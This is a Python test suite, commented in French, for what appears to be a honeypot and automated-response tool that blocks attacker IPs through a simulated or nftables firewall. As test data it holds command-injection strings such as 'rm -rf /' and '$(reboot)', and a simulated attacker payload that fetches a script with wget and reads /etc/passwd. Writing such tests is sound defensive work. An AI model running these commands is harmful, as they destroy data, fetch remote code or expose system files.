from datetime import timedelta

import pytest
from fastapi.testclient import TestClient
from sqlalchemy.exc import IntegrityError

from cerberus.api import create_app
from cerberus.db import Base, make_engine, make_session_factory
from cerberus.models import BlockedIP, Incident, utcnow
from cerberus.soar import (NftablesFirewall, Result, SimulatedFirewall, SoarConfig, SoarEngine,
                           build_engine_from_env, parse_whitelist)

KEY = "cle-de-test-0123456789"
H = {"X-API-Key": KEY}


def make(score=80, ip="203.0.113.7", firewall=None, **cfg):
    engine = make_engine("sqlite://")
    Base.metadata.create_all(engine)
    sf = make_session_factory(engine)
    s = sf()
    fw = firewall or SimulatedFirewall()
    soar = SoarEngine(fw, SoarConfig(**cfg))
    inc = Incident(src_ip=ip, score=score)
    s.add(inc); s.commit()
    return s, fw, soar, inc


# --- décisions -----------------------------------------------------------------

def test_below_threshold_does_nothing():
    s, fw, soar, inc = make(score=49)
    assert soar.evaluate(s, inc).action == "none"
    assert fw.calls == [] and s.query(BlockedIP).count() == 0


def test_high_score_is_blocked_in_simulation():
    s, fw, soar, inc = make(score=80)
    assert soar.evaluate(s, inc).action == "blocked"
    b = s.query(BlockedIP).one()
    assert b.simulated is True and b.active is True and b.ip == "203.0.113.7"
    assert inc.status == "contained"
    assert fw.calls == [("block", "203.0.113.7", 3600)]
    assert timedelta(minutes=59) < (b.expires_at.replace(tzinfo=None) - b.blocked_at.replace(tzinfo=None)) <= timedelta(hours=1)


def test_whitelisted_ip_is_never_blocked_even_at_100():
    s, fw, soar, inc = make(score=100, ip="10.1.2.3", whitelist=parse_whitelist("10.0.0.0/8"))
    assert soar.evaluate(s, inc).action == "whitelisted"
    assert fw.calls == [] and s.query(BlockedIP).count() == 0


def test_loopback_is_always_protected():
    s, fw, soar, inc = make(score=100, ip="127.0.0.1", whitelist=parse_whitelist(""))
    assert soar.evaluate(s, inc).action == "whitelisted"


def test_ipv4_mapped_ipv6_cannot_bypass_whitelist():
    s, fw, soar, inc = make(score=100, ip="203.0.113.7", whitelist=parse_whitelist("203.0.113.0/24"))
    assert soar.is_whitelisted("::ffff:203.0.113.7") is True


def test_already_blocked_is_not_duplicated():
    s, fw, soar, inc = make(score=80)
    soar.evaluate(s, inc)
    assert soar.evaluate(s, inc).action == "already_blocked"
    assert s.query(BlockedIP).count() == 1 and len(fw.calls) == 1


def test_database_forbids_two_active_blocks_for_one_ip():
    s, *_ = make()
    s.add(BlockedIP(ip="192.0.2.5")); s.commit()
    s.add(BlockedIP(ip="192.0.2.5"))
    with pytest.raises(IntegrityError):
        s.commit()


def test_firewall_failure_is_not_recorded_as_blocked():
    class Broken:
        simulated = False
        def block(self, ip, ttl): raise RuntimeError("nft indisponible")
        def unblock(self, ip): pass
    s, _, soar, inc = make(score=90, firewall=Broken())
    d = soar.evaluate(s, inc)
    assert d.action == "error" and "nft indisponible" in d.detail
    assert s.query(BlockedIP).count() == 0 and inc.status == "open"


# --- expiration et levée manuelle -----------------------------------------------

def test_expiry_lifts_block_and_closes_incident():
    s, fw, soar, inc = make(score=80)
    soar.evaluate(s, inc)
    assert soar.expire(s, now=utcnow() + timedelta(minutes=30)) == 0       # trop tôt
    assert soar.expire(s, now=utcnow() + timedelta(hours=2)) == 1          # échu
    b = s.query(BlockedIP).one()
    assert b.active is False and inc.status == "closed"
    assert fw.calls[-1] == ("unblock", "203.0.113.7")


def test_manual_release():
    s, fw, soar, inc = make(score=80)
    soar.evaluate(s, inc)
    bid = s.query(BlockedIP).one().id
    assert soar.release(s, bid) == "released"
    assert soar.release(s, bid) == "inactive"
    assert soar.release(s, 999) == "not_found"


def test_failed_unblock_keeps_block_active_for_retry():
    class Stuck(SimulatedFirewall):
        def unblock(self, ip): raise RuntimeError("boom")
    s, _, soar, inc = make(score=80, firewall=Stuck())
    soar.evaluate(s, inc)
    assert soar.expire(s, now=utcnow() + timedelta(hours=2)) == 0
    assert s.query(BlockedIP).one().active is True


# --- nftables (aucune commande réelle : on vérifie ce qui SERAIT exécuté) -------

class FakeRunner:
    def __init__(self, probe_rc=0, get_rc=0):
        self.calls, self.probe_rc, self.get_rc = [], probe_rc, get_rc
    def __call__(self, args, stdin=None):
        self.calls.append((args, stdin))
        if args[:3] == ["nft", "list", "table"]:
            return Result(self.probe_rc, "")
        if args[:3] == ["nft", "get", "element"]:
            return Result(self.get_rc, "")
        return Result(0, "")


def test_nft_block_and_unblock_commands():
    r = FakeRunner(); fw = NftablesFirewall(runner=r)
    fw.block("203.0.113.7", 3600)
    fw.block("2001:DB8::1", 60)
    fw.unblock("203.0.113.7")
    assert r.calls[0][0] == ["nft", "add", "element", "inet", "cerberus", "blocked4", "{", "203.0.113.7", "timeout", "3600s", "}"]
    assert r.calls[1][0][5] == "blocked6" and r.calls[1][0][7] == "2001:db8::1"
    assert r.calls[2][0][:3] == ["nft", "get", "element"]          # on vérifie d'abord que l'entrée existe
    assert r.calls[3][0] == ["nft", "delete", "element", "inet", "cerberus", "blocked4", "{", "203.0.113.7", "}"]


def test_nft_unblock_of_entry_already_expired_by_kernel_is_success():
    r = FakeRunner(get_rc=1); fw = NftablesFirewall(runner=r)
    fw.unblock("203.0.113.7")                                       # ne lève pas
    assert [c[0][1] for c in r.calls] == ["get"]                    # et ne tente pas de delete


def test_nft_rejects_injection_before_running_anything():
    r = FakeRunner(); fw = NftablesFirewall(runner=r)
    for bad in ("1.2.3.4; rm -rf /", "$(reboot)", "1.2.3.4 }", ""):
        with pytest.raises(ValueError):
            fw.block(bad, 60)
    assert r.calls == []


def test_nft_setup_is_idempotent():
    r = FakeRunner(probe_rc=0); NftablesFirewall(runner=r).setup()
    assert len(r.calls) == 1                       # la table existe : on n'y touche pas
    r = FakeRunner(probe_rc=1); NftablesFirewall(runner=r).setup()
    assert r.calls[1][0] == ["nft", "-f", "-"] and "blocked4" in r.calls[1][1]


def test_nft_error_is_raised():
    fw = NftablesFirewall(runner=lambda a, i=None: Result(1, "Operation not permitted"))
    with pytest.raises(RuntimeError, match="Operation not permitted"):
        fw.block("203.0.113.7", 60)


# --- configuration ---------------------------------------------------------------

def test_default_mode_is_simulation():
    assert build_engine_from_env({}).firewall.simulated is True


def test_enforce_requires_whitelist():
    with pytest.raises(ValueError, match="CERBERUS_WHITELIST"):
        build_engine_from_env({"CERBERUS_MODE": "enforce"})


def test_unknown_mode_is_refused():
    with pytest.raises(ValueError):
        build_engine_from_env({"CERBERUS_MODE": "yolo"})


# --- bout en bout par l'API ---------------------------------------------------------

def test_api_blocks_then_releases():
    engine = make_engine("sqlite://"); sf = make_session_factory(engine)
    fw = SimulatedFirewall()
    c = TestClient(create_app(sf, engine, KEY, soar=SoarEngine(fw, SoarConfig())))
    c.post("/decoys", json={"name": "ssh-1", "kind": "ssh", "port": 2222}, headers=H)

    quiet = c.post("/events", json={"decoy": "ssh-1", "src_ip": "198.51.100.4", "action": "connect"}, headers=H).json()
    assert quiet["soar_action"] == "none"

    attack = {"decoy": "ssh-1", "src_ip": "203.0.113.7", "action": "command",
              "payload": "wget http://x/y.sh; chmod +x y.sh; cat /etc/passwd"}
    r = c.post("/events", json=attack, headers=H).json()
    assert r["incident_level"] == "high" and r["soar_action"] == "blocked"

    blocked = c.get("/blocked", headers=H).json()
    assert len(blocked) == 1 and blocked[0]["ip"] == "203.0.113.7" and blocked[0]["simulated"] is True
    assert c.get("/health").json()["mode"] == "simulate"

    assert c.post(f"/blocked/{blocked[0]['id']}/release", headers=H).status_code == 200
    assert c.post(f"/blocked/{blocked[0]['id']}/release", headers=H).status_code == 409
    assert c.post("/blocked/999/release", headers=H).status_code == 404
    assert c.get("/blocked", headers=H).json() == []
    assert c.get("/blocked").status_code == 401
